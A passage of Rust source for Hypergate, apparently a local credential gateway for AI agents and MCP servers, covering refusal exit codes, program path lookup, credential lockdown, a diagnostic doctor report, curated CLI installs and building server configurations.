        Some(code) => ExitCode::from(u8::try_from(code.clamp(0, 255)).unwrap_or(1)),
        None => ExitCode::from(1),
    })
}

/// Exit status for a refused credential: 78 when it is not set up (or signed
/// out), 77 when it exists but this agent has no grant. The sentence says what
/// to do; the last stderr line is the fixed, parseable one other tools rely on.
/// A child's own exit code never goes through here, so it passes unchanged.
pub fn refusal_exit(r: &api::Refusal) -> ExitCode {
    let set_up = r.code == "not_set_up";
    eprintln!("hypergate: {}", r.message);
    eprintln!("{}", needs_line(set_up, &r.id, &r.name));
    ExitCode::from(refusal_status(set_up))
}

/// 78 (EX_CONFIG) for not set up, 77 (EX_NOPERM) for not allowed.
pub fn refusal_status(set_up: bool) -> u8 {
    if set_up { 78 } else { 77 }
}

pub fn needs_line(set_up: bool, id: &str, name: &str) -> String {
    let name: String = name
        .chars()
        .map(|c| match c {
            '"' => '\'',
            '\r' | '\n' | '\\' => ' ',
            c => c,
        })
        .collect();
    format!(
        "hypergate: {} id={id} name=\"{name}\"",
        if set_up { "needs-setup" } else { "needs-access" }
    )
}

/// `hypergate run --check`: ask whether a run would be allowed, without running
/// anything. The daemon answers yes or no and sends no value, so there is
/// nothing here to inject or print.
fn check_credentials(agent: Option<&str>, with: &[String], profile: Option<&str>) -> Result<ExitCode, String> {
    if with.is_empty() {
        return Err("--check needs at least one --with <credential id>".into());
    }
    let (cwd, remote) = here();
    let ctx = api::RunContext {
        profile,
        cwd: cwd.as_deref(),
        remote: remote.as_deref(),
    };
    match api::resolve_credentials_checked(agent, with, None, &[], &ctx, true)? {
        api::Resolved::Ok(_) => {
            println!("ok: {}", with.join(", "));
            Ok(ExitCode::SUCCESS)
        }
        api::Resolved::Refused(r) => Ok(refusal_exit(&r)),
    }
}

/// Drop a matched pair of surrounding double quotes. argv never goes through
/// a shell, so a program named `"C:\Program Files\x\gh.exe"` arrives with the
/// quotes as part of the string; a lone quote is left alone rather than guessed.
fn strip_quotes(s: &str) -> &str {
    let bytes = s.as_bytes();
    if bytes.len() >= 2 && bytes[0] == b'"' && bytes[bytes.len() - 1] == b'"' {
        &s[1..s.len() - 1]
    } else {
        s
    }
}

/// Executable extensions to try for a bare name: PATHEXT on Windows (then the
/// bare name), nothing on POSIX.
fn path_exts() -> Vec<String> {
    if cfg!(windows) {
        std::env::var("PATHEXT")
            .unwrap_or_else(|_| ".COM;.EXE;.BAT;.CMD".into())
            .split(';')
            .map(|e| e.trim().to_string())
            .filter(|e| !e.is_empty())
            .chain(std::iter::once(String::new()))
            .collect()
    } else {
        vec![String::new()]
    }
}

/// Turn `argv[0]` into the absolute path a shell would run.
///
/// A name with a path separator is taken as a path (made absolute against
/// `cwd`); a bare name is looked up on `path_var`, in order, the way a shell
/// does. Unlike `paths::find_on_path` this never looks beside the hypergate
/// binary first: the program has to be the one the user's PATH means.
pub fn resolve_program(
    argv0: &str,
    path_var: Option<&std::ffi::OsStr>,
    cwd: &std::path::Path,
    exts: &[String],
) -> Option<std::path::PathBuf> {
    let has_sep = argv0.contains('/') || (cfg!(windows) && argv0.contains('\\'));
    if has_sep {
        let p = std::path::Path::new(argv0);
        let abs = if p.is_absolute() { p.to_path_buf() } else { cwd.join(p) };
        return abs.is_file().then_some(abs);
    }
    for dir in std::env::split_paths(path_var?) {
        for ext in exts {
            let candidate = dir.join(format!("{argv0}{ext}"));
            // A file without an execute bit is not a command on POSIX: the
            // shell (and execvp) would skip it and keep searching, so do we.
            if candidate.is_file() && is_executable(&candidate) {
                // A relative PATH entry (`.`, `bin`) resolves against cwd, the
                // same way the shell would have run it.
                return Some(if candidate.is_absolute() {
                    candidate
                } else {
                    cwd.join(candidate)
                });
            }
        }
    }
    None
}

#[cfg(unix)]
fn is_executable(p: &std::path::Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(p)
        .map(|m| m.permissions().mode() & 0o111 != 0)
        .unwrap_or(false)
}

/// Windows decides by extension (PATHEXT), which the caller already applied.
#[cfg(not(unix))]
fn is_executable(_: &std::path::Path) -> bool {
    true
}

/// What `cred programs` asked for: `Some(Some(list))` bind exactly these,
/// `Some(None)` restore the default, `None` just show the binding.
fn programs_change(programs: &[String], default: bool, none: bool) -> Option<Option<Vec<String>>> {
    if default {
        Some(None)
    } else if none {
        Some(Some(Vec::new()))
    } else if programs.is_empty() {
        None
    } else {
        Some(Some(programs.to_vec()))
    }
}

/// One credential's metadata row, by id.
fn credential_row(id: &str) -> Result<Value, String> {
    let all = api::credentials()?;
    all.as_array()
        .and_then(|rows| rows.iter().find(|r| r["id"].as_str() == Some(id)).cloned())
        .ok_or_else(|| format!("no credential with id `{id}` (see `hypergate cred ls`)"))
}

/// How a credential's binding reads: the explicit list, or the default.
fn describe_programs(row: &Value) -> String {
    let names = |v: &Value| -> Vec<String> {
        v.as_array()
            .map(|a| a.iter().filter_map(Value::as_str).map(str::to_string).collect())
            .unwrap_or_default()
    };
    if row.get("programs").is_some_and(Value::is_array) {
        let list = names(&row["programs"]);
        if list.is_empty() {
            "no programs".into()
        } else {
            list.join(", ")
        }
    } else {
        let list = names(&row["defaultPrograms"]);
        if list.is_empty() {
            "no programs (no default; bind one with `hypergate cred programs <id> <program>`)".into()
        } else {
            format!("{} (default)", list.join(", "))
        }
    }
}

pub fn cred_programs_human(id: &str, programs: &[String], default: bool, none: bool) -> Result<ExitCode, String> {
    let row = match programs_change(programs, default, none) {
        Some(change) => api::set_credential_programs(id, change.as_deref())?,
        None => credential_row(id)?,
    };
    println!("{id}: {}", describe_programs(&row));
    Ok(ExitCode::SUCCESS)
}

pub fn lockdown_json(action: &LockdownAction) -> Result<Value, String> {
    match action {
        LockdownAction::On => api::set_lockdown(true),
        LockdownAction::Off => api::set_lockdown(false),
        LockdownAction::Status => api::lockdown_status(),
    }
}

/// The status block, in words. Says plainly when this machine cannot confirm
/// it is you, because lockdown without that is a much weaker lock.
fn describe_lockdown(v: &Value) -> String {
    let on = v["enabled"].as_bool().unwrap_or(false);
    let presence = &v["presence"];
    let mut out = format!("Credential lockdown: {}", if on { "on" } else { "off" });
    if presence["available"].as_bool().unwrap_or(false) {
        out.push_str(&format!(
            "\nConfirmation: {} (asked before anything widens access)",
            presence["method"].as_str().unwrap_or("available")
        ));
    } else {
        out.push_str("\nConfirmation: unavailable on this machine");
        if let Some(d) = presence["detail"].as_str() {
            out.push_str(&format!(" ({d})"));
        }
        if on {
            out.push_str(
                "\nAgents still never receive values, but grants, key changes and turning lockdown off fall back to the master token alone.",
            );
        }
    }
    if v["consent"].as_str() == Some("unavailable") {
        out.push_str("\nNo confirmation prompt was shown: this machine cannot ask.");
    }
    out
}

pub fn lockdown_human(action: &LockdownAction) -> Result<ExitCode, String> {
    let v = lockdown_json(action)?;
    println!("{}", describe_lockdown(&v));
    Ok(ExitCode::SUCCESS)
}

pub fn targets_human() -> Result<ExitCode, String> {
    let value = api::connect_targets()?;
    let rows = value["targets"].as_array().ok_or("unexpected targets response")?;
    println!("{:<20}  {:<10}  RUNNABLE", "TARGET", "DETECTED");
    for row in rows {
        println!(
            "{:<20}  {:<10}  {}",
            row["id"].as_str().unwrap_or("?"),
            if row["found"].as_bool().unwrap_or(false) {
                "yes"
            } else {
                "no"
            },
            if row["runnable"].as_bool().unwrap_or(false) {
                "yes"
            } else {
                "no"
            }
        );
    }
    Ok(ExitCode::SUCCESS)
}

pub fn cli_ls_human() -> Result<ExitCode, String> {
    let rows = api::cli_status()?;
    let rows = rows.as_array().ok_or("unexpected CLI catalog response")?;
    println!("{:<18}  {:<18}  NAME", "COMMAND", "VERSION");
    for row in rows {
        println!(
            "{:<18}  {:<18}  {}",
            row["command"].as_str().unwrap_or("?"),
            row["version"]
                .as_str()
                .or_else(|| row["detectedVersion"].as_str())
                .unwrap_or("not found"),
            row["name"].as_str().unwrap_or("")
        );
    }
    Ok(ExitCode::SUCCESS)
}

pub fn cli_search_human(query: &str) -> Result<ExitCode, String> {
    let rows = api::cli_search(query)?;
    println!("{:<24}  {:<18}  {:<10}  POPULARITY", "NAME", "COMMAND", "CHANNEL");
    for row in rows.as_array().ok_or("unexpected CLI search response")? {
        println!(
            "{:<24}  {:<18}  {:<10}  {}",
            row["name"].as_str().unwrap_or(""),
            row["command"].as_str().unwrap_or(""),
            row["channel"].as_str().unwrap_or(""),
            row["downloads"]
                .as_u64()
                .or_else(|| row["popularity"].as_u64())
                .map(|n| n.to_string())
                .unwrap_or_else(|| "—".into())
        );
    }
    Ok(ExitCode::SUCCESS)
}

pub fn cli_check_human(command: &str) -> Result<ExitCode, String> {
    let row = api::cli_check(command)?;
    println!(
        "{}: {}",
        command,
        if row["installed"]
            .as_bool()
            .or_else(|| row["found"].as_bool())
            .unwrap_or(false)
        {
            row["version"].as_str().unwrap_or("detected")
        } else {
            "not found"
        }
    );
    Ok(ExitCode::SUCCESS)
}

pub fn cli_install_human(id: &str, run: bool) -> Result<ExitCode, String> {
    let catalog = api::cli_catalog()?;
    let entry = catalog
        .as_array()
        .and_then(|a| a.iter().find(|v| v["id"].as_str() == Some(id)))
        .ok_or_else(|| format!("`{id}` is not in the curated CLI catalog"))?;
    let instruction = entry["install"]
        .as_str()
        .ok_or_else(|| format!("no curated install instruction is available for `{id}`"))?;
    if !run {
        println!("{instruction}");
        println!(
            "(run it with `--run` when Hypergate can run it: a package-manager command, or the vendor's own install script)"
        );
        return Ok(ExitCode::SUCCESS);
    }
    let argv = curated_install_argv(entry, instruction);
    let Some(argv) = argv else {
        println!("{instruction}");
        println!("This is a manual install instruction and was not executed.");
        return Ok(ExitCode::SUCCESS);
    };
    let status = std::process::Command::new(&argv[0])
        .args(&argv[1..])
        .status()
        .map_err(|e| format!("could not run curated installer: {e}"))?;
    println!("Installer exited with {}", status.code().unwrap_or(1));
    Ok(if status.success() {
        ExitCode::SUCCESS
    } else {
        ExitCode::from(1)
    })
}

pub fn usage_human() -> Result<ExitCode, String> {
    let value = api::analytics_value()?;
    println!("Calls     {}", value["totalCalls"].as_u64().unwrap_or(0));
    println!("Errors    {}", value["totalErrors"].as_u64().unwrap_or(0));
    if let Some(rows) = value["servers"].as_array() {
        println!("\nSERVER                 CALLS  ERRORS");
        for row in rows {
            println!(
                "{:<22}  {:>5}  {:>6}",
                row["server"].as_str().unwrap_or(""),
                row["calls"].as_u64().unwrap_or(0),
                row["errors"].as_u64().unwrap_or(0)
            );
        }
    }
    Ok(ExitCode::SUCCESS)
}

pub fn doctor_human(report: &Value) -> Result<ExitCode, String> {
    const LABELS: [&str; 10] = [
        "Daemon",
        "Token",
        "Keychain",
        "Authentication",
        "Allowed hosts",
        "Agents",
        "Servers",
        "Data",
        "VERDICT",
        "Action",
    ];
    let label_width = LABELS.iter().map(|label| label.len()).max().unwrap_or(0) + 1;
    println!(
        "{:<label_width$}{}",
        "Daemon",
        if report["daemon"]["running"].as_bool().unwrap_or(false) {
            format!(
                "running v{} on port {}",
                report["daemon"]["version"].as_str().unwrap_or("?"),
                report["daemon"]["port"]
            )
        } else {
            "not running".into()
        }
    );
    println!(
        "{:<label_width$}{}",
        "Token",
        report["auth"]["tokenSource"].as_str().unwrap_or("none")
    );
    println!(
        "{:<label_width$}{}",
        "Keychain",
        if report["auth"]["keychainAvailable"].as_bool().unwrap_or(false) {
            "available"
        } else {
            "unavailable"
        }
    );
    println!(
        "{:<label_width$}{}",
        "Authentication",
        if report["auth"]["disabled"].as_bool().unwrap_or(false) {
            "DISABLED"
        } else {
            "enabled"
        }
    );
    println!(
        "{:<label_width$}{}",
        "Allowed hosts",
        report["auth"]["allowedHosts"]
            .as_str()
            .filter(|s| !s.is_empty())
            .unwrap_or("none")
    );
    println!(
        "{:<label_width$}{}",
        "Agents",
        report["agents"]["count"].as_u64().unwrap_or(0)
    );
    println!(
        "{:<label_width$}{}",
        "Servers",
        report["servers"].as_array().map(Vec::len).unwrap_or(0)
    );
    println!(
        "{:<label_width$}{}",
        "Data",
        report["dataDirectory"].as_str().unwrap_or("")
    );
    if report["problems"].as_bool().unwrap_or(false) {
        println!("{:<label_width$}NOT READY", "VERDICT");
        if !report["daemon"]["running"].as_bool().unwrap_or(false) {
            println!("{:<label_width$}run `hypergate start`.", "Action");
        }
        if report["auth"]["disabled"].as_bool().unwrap_or(false) {
            println!("{:<label_width$}unset HYPERGATE_NO_AUTH.", "Action");
        }
        if report["auth"]["tokenSource"] == "file" && report["auth"]["keychainAvailable"].as_bool().unwrap_or(false) {
            println!("{:<label_width$}move the master token into the OS keychain.", "Action");
        }
        Ok(ExitCode::from(1))
    } else {
        println!("{:<label_width$}READY (warnings may apply)", "VERDICT");
        Ok(ExitCode::SUCCESS)
    }
}

pub fn start_json(open: bool, shortcut: bool, desktop: bool) -> Result<Value, String> {
    let _ = (open, shortcut, desktop);
    if !api::is_up() {
        let _ = crate::secrets::adopt_gateway_token();
        let pid = crate::daemon::spawn_detached()?;
        if !crate::daemon::wait_until_up(std::time::Duration::from_secs(20)) {
            return Err(format!("daemon (pid {pid}) did not answer /health within 20s"));
        }
    }
    Ok(json!({ "running": api::is_up(), "url": api::ui_url() }))
}

pub fn restart_json() -> Result<Value, String> {
    let _ = crate::daemon::stop();
    let _ = crate::secrets::adopt_gateway_token();
    let pid = crate::daemon::spawn_detached()?;
    if crate::daemon::wait_until_up(std::time::Duration::from_secs(20)) {
        Ok(json!({ "running": true, "pid": pid }))
    } else {
        Err(format!("daemon (pid {pid}) did not answer /health within 20s"))
    }
}

pub fn management_json(command: &Command) -> Result<Value, String> {
    match command {
        Command::Add {
            target,
            connector,
            run,
            id,
            name,
            connection,
            command,
            args,
            env,
            secrets,
            runtime,
            image,
            url,
            cwd,
            no_start,
        } => {
            let mut options = AddOptions {
                id: id.clone(),
                name: name.clone(),
                connection: connection.clone(),
                command: command.clone(),
                args: args.clone(),
                env: env.clone(),
                secrets: secrets.clone(),
                runtime: runtime.clone(),
                image: image.clone(),
                url: url.clone(),
                cwd: cwd.clone(),
                start: !no_start,
            };
            let entry = match resolve_app(target, connector.as_deref(), *run, &mut options)? {
                AppTarget::Cli(id) => return install_cli_json(&id, *run),
                AppTarget::Mcp(entry) => entry,
            };
            let config = build_add_config(entry.as_deref(), &options, &|k| std::env::var(k).ok())?;
            api::add_server(&config)
        }
        Command::Rm { id } => {
            api::remove_server(id)?;
            Ok(json!({ "removed": id }))
        }
        Command::Server { action } => {
            match action {
                ServerAction::Start { id } => api::start_server(id)?,
                ServerAction::Stop { id } => api::stop_server(id)?,
                ServerAction::Restart { id } => api::restart_server(id)?,
            }
            Ok(
                json!({ "server": match action { ServerAction::Start{id} | ServerAction::Stop{id} | ServerAction::Restart{id} => id } }),
            )
        }
        Command::McpHeaders { agent, create } => {
            serde_json::from_str(&mcp_headers(agent, *create)?).map_err(|e| e.to_string())
        }
        Command::Secret { action } => match action {
            SecretAction::Check => Ok(json!({ "available": crate::secrets::available() })),
            SecretAction::Get { key } => Ok(json!({ "key": key, "value": crate::secrets::get(key)? })),
            SecretAction::Set { key } => {
                let mut value = String::new();
                std::io::stdin()
                    .read_to_string(&mut value)
                    .map_err(|e| format!("could not read the value from stdin: {e}"))?;
                crate::secrets::set(key, &value)?;
                Ok(json!({ "key": key, "stored": true }))
            }
            SecretAction::Delete { key } => {
                crate::secrets::delete(key)?;
                Ok(json!({ "deleted": key }))
            }
        },
        Command::Shortcut { action } => match action {
            ShortcutAction::Status => Ok(json!(
                crate::shortcut::status()?
                    .into_iter()
                    .map(|e| json!({"label": e.label, "exists": e.exists(), "path": e.path}))
                    .collect::<Vec<_>>()
            )),
            ShortcutAction::Install { desktop } => Ok(
                json!({"created": crate::shortcut::install(*desktop)?.into_iter().map(|p| p.display().to_string()).collect::<Vec<_>>() }),
            ),
            ShortcutAction::Uninstall => Ok(
                json!({"removed": crate::shortcut::uninstall()?.into_iter().map(|p| p.display().to_string()).collect::<Vec<_>>() }),
            ),
        },
        Command::Autostart { action } => match action {
            AutostartAction::Status => Ok(json!({"enabled": crate::autostart::is_enabled()})),
            AutostartAction::On => {
                crate::autostart::enable()?;
                Ok(json!({"enabled": true}))
            }
            AutostartAction::Off => {
                crate::autostart::disable()?;
                Ok(json!({"enabled": false}))
            }
        },
        _ => Err("unsupported management command".into()),
    }
}

pub fn agent_token(id: &str) -> Result<Value, String> {
    let agents = api::agents()?;
    agents
        .as_array()
        .and_then(|a| a.iter().find(|v| v.get("id").and_then(Value::as_str) == Some(id)))
        .and_then(|v| v.get("token"))
        .cloned()
        .ok_or_else(|| format!("agent `{id}` not found"))
}

pub fn cli_json(action: &crate::CliAction) -> Result<Value, String> {
    match action {
        crate::CliAction::Ls => api::cli_status(),
        crate::CliAction::Search { query } => api::cli_search(query),
        crate::CliAction::Check { command } => api::cli_check(command),
        crate::CliAction::Install { id, run, yes } => install_cli_json(id, *run || *yes),
    }
}

pub fn install_cli_json(id: &str, run: bool) -> Result<Value, String> {
    let catalog = api::cli_catalog()?;
    let entry = catalog
        .as_array()
        .and_then(|a| a.iter().find(|v| v.get("id").and_then(Value::as_str) == Some(id)))
        .ok_or_else(|| format!("`{id}` is not in the curated CLI catalog"))?;
    let option = entry["install"]
        .as_str()
        .ok_or_else(|| format!("no curated install instruction is available for `{id}`"))?;
    if !run {
        return Ok(json!({ "id": id, "command": option, "executed": false }));
    }
    let Some(argv) = curated_install_argv(entry, option) else {
        return Ok(json!({ "id": id, "command": option, "executed": false, "manual": true }));
    };
    let status = std::process::Command::new(&argv[0])
        .args(&argv[1..])
        .status()
        .map_err(|e| format!("could not run curated installer: {e}"))?;
    Ok(json!({ "id": id, "command": option, "executed": true, "exitCode": status.code().unwrap_or(1) }))
}

pub fn doctor_json() -> Result<Value, String> {
    let health = api::health();
    let keychain = crate::secrets::available();
    let token_source = if crate::secrets::get("gateway-token").ok().flatten().is_some() {
        "keychain"
    } else if crate::paths::token_file().is_file() {
        "file"
    } else {
        "none"
    };
    let agents = api::agents().unwrap_or_else(|_| json!([]));
    let (mut wildcard, mut scoped) = (0_u64, 0_u64);
    if let Some(items) = agents.as_array() {
        for item in items {
            if item["servers"].as_str() == Some("*") {
                wildcard += 1;
            } else {
                scoped += 1;
            }
        }
    }
    let h = health.as_ref().ok();
    let path_notice = crate::shortcut::path_notice();
    let problems = h.is_none()
        || std::env::var("HYPERGATE_NO_AUTH").ok().as_deref() == Some("1")
        || (keychain && token_source == "file");
    Ok(json!({
        "daemon": { "running": h.is_some(), "version": h.map(|v| v.version.clone()), "port": crate::paths::port() },
        "auth": { "tokenSource": token_source, "keychainAvailable": keychain, "disabled": std::env::var("HYPERGATE_NO_AUTH").ok().as_deref() == Some("1"), "allowedHosts": std::env::var("HYPERGATE_ALLOWED_HOSTS").unwrap_or_default() },
        "agents": { "count": agents.as_array().map(Vec::len).unwrap_or(0), "wildcard": wildcard, "scoped": scoped },
        "servers": api::servers_value().unwrap_or_else(|_| json!([])),
        "update": api::update().ok(),
        "autostart": { "enabled": crate::autostart::is_enabled() },
        "shortcut": crate::shortcut::status().ok().map(|items| items.into_iter().map(|item| json!({ "label": item.label, "exists": item.exists(), "path": item.path })).collect::<Vec<_>>()).unwrap_or_default(),
        "pathNotice": path_notice,
        "dataDirectory": crate::paths::data_dir(),
        "problems": problems
    }))
}

/// Everything `hypergate add` can override on top of a catalog entry.
#[derive(Debug, Default, Clone)]
pub struct AddOptions {
    pub id: Option<String>,
    pub name: Option<String>,
    pub connection: Option<String>,
    pub command: Option<String>,
    pub args: Vec<String>,
    pub env: Vec<String>,
    pub secrets: Vec<String>,
    pub runtime: Option<String>,
    pub image: Option<String>,
    pub url: Option<String>,
    pub cwd: Option<String>,
    pub start: bool,
}

pub fn resolve_registry_connection(
    entry: &RegistryEntry,
    connection_id: Option<&str>,
) -> Result<RegistryEntry, String> {
    if entry.connections.is_empty() {
        if let Some(id) = connection_id {
            return Err(format!(
                "entry `{}` has no connection options; remove `--connection {id}`",
                entry.id
            ));
        }
        return Ok(entry.clone());
    }
    let connection = match connection_id {
        Some(id) => entry.connections.iter().find(|c| c.id == id),
        None => entry.connections.first(),
    }
    .ok_or_else(|| {
        let ids = entry
            .connections
            .iter()
            .map(|c| c.id.as_str())
            .collect::<Vec<_>>()
            .join(", ");
        format!(
            "unknown connection `{}` for `{}`; choose one of: {}",
            connection_id.unwrap_or(""),
            entry.id,
            ids
        )
    })?;

    let mut resolved = entry.clone();
    resolved.runtime = connection.runtime.clone();
    resolved.command = connection.command.clone().unwrap_or_default();
    resolved.args = connection.args.clone().unwrap_or_default();
    resolved.image = connection.image.clone();
    resolved.url = connection.url.clone();
    resolved.transport = connection.transport.clone();
    resolved.auth = connection.auth.clone();
    resolved.client_id = connection.client_id.clone();
    resolved.scope = connection.scope.clone();
    resolved.requires = connection.requires.clone().unwrap_or_default();
    resolved.note = connection.note.clone();
    resolved.connections.clear();
    Ok(resolved)
}

/// Split a `KEY=VALUE` pair. The value may contain `=`; the key may not, which
/// is also what the OS enforces for environment variables.
pub fn parse_kv(raw: &str) -> Result<(String, String), String> {
    let (key, value) = raw
        .split_once('=')
        .ok_or_else(|| format!("expected KEY=VALUE, got `{raw}`"))?;
    let key = key.trim();
    if key.is_empty() {
        return Err(format!("missing key in `{raw}`"));
    }
    Ok((key.to_string(), value.to_string()))
}

fn kv_map(pairs: &[String]) -> Result<Map<String, Value>, String> {
    let mut out = Map::new();
    for pair in pairs {
        let (k, v) = parse_kv(pair)?;
        out.insert(k, Value::String(v));
    }
    Ok(out)
}

/// Build the `POST /api/servers` payload from an optional catalog entry plus
/// command-line overrides.
///
/// `lookup_env` supplies values for a catalog entry's `requires` keys that the
/// user didn't pass explicitly. It is injected rather than read directly so this
/// stays a pure function. Anything sourced that way is treated as a secret,
/// because that is what `requires` keys are in practice (API tokens).
pub fn build_add_config(
    entry: Option<&RegistryEntry>,
    opts: &AddOptions,
    lookup_env: &dyn Fn(&str) -> Option<String>,
) -> Result<Value, String> {
    if entry.is_none() && opts.connection.is_some() {
        return Err("--connection only applies to catalog entries".into());
    }
    let resolved_entry = entry
        .map(|e| resolve_registry_connection(e, opts.connection.as_deref()))
        .transpose()?;
    let entry = resolved_entry.as_ref();
    let id = opts
        .id
        .clone()
        .or_else(|| entry.map(|e| e.id.clone()))
        .ok_or("a server id is required")?;
    if id.trim().is_empty() {
        return Err("a server id is required".into());
    }

    let runtime = opts
        .runtime
        .clone()
        .or_else(|| entry.map(|e| e.runtime.clone()))
        .unwrap_or_else(|| "process".into());
    if !matches!(runtime.as_str(), "process" | "docker" | "remote") {
        return Err(format!(
            "unknown runtime `{runtime}` (expected process, docker or remote)"
        ));
    }

    let command = opts
        .command
        .clone()
        .or_else(|| entry.map(|e| e.command.clone()))
        .unwrap_or_default();
    let image = opts.image.clone().or_else(|| entry.and_then(|e| e.image.clone()));
    let url = opts.url.clone().or_else(|| entry.and_then(|e| e.url.clone()));

    // Mirror the daemon's own validation so a mistake is caught before we make
    // a round trip, and the message can name the flag that would fix it.
    match runtime.as_str() {
        "remote" if url.is_none() => return Err("a remote server needs --url".into()),
        "docker" if image.is_none() && command.is_empty() => {
            return Err("a docker server needs --image (or --command)".into());
        }
        "process" if command.is_empty() => return Err("a process server needs --command".into()),
        _ => {}
    }

    let env = kv_map(&opts.env)?;
    let mut secrets = kv_map(&opts.secrets)?;

    // Fill a catalog entry's declared requirements from the environment, and
    // say plainly which ones are still missing rather than starting a server
    // that will immediately fail its own auth check.
    let mut missing = Vec::new();
    for key in entry.map(|e| e.requires.as_slice()).unwrap_or(&[]) {
        if env.contains_key(key) || secrets.contains_key(key) {
            continue;
        }
        match lookup_env(key) {
            Some(v) if !v.is_empty() => {
                secrets.insert(key.clone(), Value::String(v));
            }
            _ => missing.push(key.clone()),
        }
    }
    if !missing.is_empty() {
        return Err(format!(
            "{} needs {}. Pass --secret KEY=VALUE (or set it in your environment).",
            entry.map(|e| e.name.as_str()).unwrap_or(id.as_str()),
            missing.join(", ")
        ));
    }

    let args: Vec<String> = if opts.args.is_empty() {
        entry.map(|e| e.args.clone()).unwrap_or_default()
    } else {
        opts.args.clone()
    };

    let mut cfg = Map::new();
    cfg.insert("id".into(), json!(id));
    cfg.insert(
        "name".into(),
        json!(
            opts.name
                .clone()
                .or_else(|| entry.map(|e| e.name.clone()))
                .unwrap_or_else(|| id.clone())
        ),
    );
    cfg.insert("runtime".into(), json!(runtime));
    cfg.insert("command".into(), json!(command));
    cfg.insert("args".into(), json!(args));
    cfg.insert("enabled".into(), json!(opts.start));
    if !env.is_empty() {
        cfg.insert("env".into(), Value::Object(env));
    }
    if !secrets.is_empty() {
        cfg.insert("secrets".into(), Value::Object(secrets));
    }
    if let Some(image) = image {
        cfg.insert("image".into(), json!(image));
    }
    if let Some(url) = url {
        cfg.insert("url".into(), json!(url));
    }
    if let Some(cwd) = &opts.cwd {
        cfg.insert("cwd".into(), json!(cwd));
    }
    if runtime == "remote"
        && let Some(entry) = entry
    {
        if let Some(t) = &entry.transport {
            cfg.insert("transport".into(), json!(t));
        }
        if let Some(a) = &entry.auth {
            cfg.insert("auth".into(), json!(a));
        }
        if let Some(c) = &entry.client_id {
            cfg.insert("clientId".into(), json!(c));
        }
        if let Some(s) = &entry.scope {
            cfg.insert("scope".into(), json!(s));
        }
    }
    Ok(Value::Object(cfg))
}

/// Merge a positional JSON object with repeated `--arg key=value` pairs into
/// the `arguments` of a `tools/call`. A `--arg` value that parses as JSON is
/// used as JSON (so numbers and booleans work); anything else stays a string,
/// which is what a shell user means by `--arg path=/tmp/x`.
pub fn parse_tool_args(json_body: Option<&str>, pairs: &[String]) -> Result<Value, String> {
    let mut out = match json_body {
        Some(raw) if !raw.trim().is_empty() => match serde_json::from_str::<Value>(raw) {
            Ok(Value::Object(map)) => map,
            Ok(_) => return Err("tool arguments must be a JSON object".into()),
            Err(e) => return Err(format!("could not parse the arguments as JSON: {e}")),
        },
        _ => Map::new(),
    };
    for pair in pairs {
        let (k, v) = parse_kv(pair)?;
        let value = serde_json::from_str::<Value>(&v).unwrap_or(Value::String(v));
        out.insert(k, value);
    }
    Ok(Value::Object(out))
}

/// Render an MCP `tools/call` result the way a terminal wants it: text parts
/// joined as-is, anything else as pretty JSON so nothing is silently dropped.
pub fn render_tool_result(result: &Value) -> String {
    let mut chunks: Vec<String> = Vec::new();
    if let Some(content) = result.get("content").and_then(Value::as_array) {
        for part in content {
            match part.get("type").and_then(Value::as_str) {
                Some("text") => chunks.push(part.get("text").and_then(Value::as_str).unwrap_or("").to_string()),
                _ => chunks.push(serde_json::to_string_pretty(part).unwrap_or_default()),
            }
        }
    }
    if chunks.is_empty()
        && let Some(structured) = result.get("structuredContent")
    {
        chunks.push(serde_json::to_string_pretty(structured).unwrap_or_default());
    }
    if chunks.is_empty() {
        return serde_json::to_string_pretty(result).unwrap_or_default();
    }
    chunks.join("\n")
}

/// Truncate to a column budget on a character boundary, for table output.
fn clip(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        return s.to_string();
    }
    let head: String = s.chars().take(max.saturating_sub(1)).collect();
    format!("{}…", head.trim_end())
}

fn print_entries(entries: &[RegistryEntry]) {
    let id_w = entries.iter().map(|e| e.id.len()).max().unwrap_or(2).max(2);
    println!("{:<id_w$}  {:<8}  {:<3}  DESCRIPTION", "ID", "RUNTIME", "", id_w = id_w);
    for e in entries {
        let marks = format!(
            "{}{}",
            if e.recommended == Some(true) { "★" } else { " " },
            if e.official == Some(true) { "✓" } else { " " }
        );
        let description = if e.connections.len() > 1 {
            format!(
                "connections: {} · {}",
                e.connections
                    .iter()
                    .map(|c| c.id.as_str())
                    .collect::<Vec<_>>()
                    .join(", "),
                e.description,
            )
        } else {
            e.description.clone()
        };
        println!(
            "{:<id_w$}  {:<8}  {:<3}  {}",
            e.id,
            e.runtime,
            marks,
            clip(&description, 72),
            id_w = id_w
        );
    }
    println!("\n★ recommended · ✓ official   Add one with: hypergate add <id>");
}

// ── commands ─────────────────────────────────────────────────────────────────

pub fn catalog(filter: Option<&str>) -> Result<(), String> {
    let needle = filter.map(str::to_lowercase);
    let entries: Vec<RegistryEntry> = api::registry()?
        .into_iter()
        .filter(|e| match &needle {
            None => true,
            Some(n) => {
                e.id.to_lowercase().contains(n)
                    || e.name.to_lowercase().contains(n)
                    || e.description.to_lowercase().contains(n)
            }
        })
        .collect();
    if entries.is_empty() {
        println!("Nothing in the curated catalog matches. Try: hypergate search <query>");
        return Ok(());
    }
    print_entries(&entries);
    Ok(())
}

pub fn search(query: &str) -> Result<(), String> {
    let entries = api::search_registry(query)?;
    if entries.is_empty() {
        println!("No servers in the official registry match `{query}`.");
        return Ok(());
    }
    print_entries(&entries);
    Ok(())
}

/// Search terms to try when looking an id up in the official registry.
///
/// Registry ids are slugified reverse-DNS names (`io-github-dave-london-pare-npm`)
/// but the registry's own search only matches a single term, so feeding it the
/// whole id finds nothing and `hypergate add <id>` would reject an id that
/// `hypergate search` had just printed. Try the id itself, then its most
/// distinctive segments: longest first, skipping the namespace boilerplate that
/// would match half the registry.
pub fn search_terms(id: &str) -> Vec<String> {
    const NOISE: [&str; 12] = [
        "io", "com", "net", "org", "ai", "dev", "app", "github", "gitlab", "mcp", "server", "tools",
    ];
    let mut terms = vec![id.to_string()];
    let mut segments: Vec<&str> = id.split('-').filter(|s| s.len() >= 3 && !NOISE.contains(s)).collect();
    // Longest first: the distinctive part of a name is rarely its shortest word.
    segments.sort_by_key(|s| std::cmp::Reverse(s.len()));
    for s in segments {
        if !terms.iter().any(|t| t == s) {
            terms.push(s.to_string());
        }
    }
    // Bounded: each term is a network round trip through the daemon.
    terms.truncate(4);
    terms
}

/// Only exact IDs from the public registry, never a fuzzy search result.
fn public_entry(id: &str) -> Result<Option<RegistryEntry>, String> {
    for term in search_terms(id) {
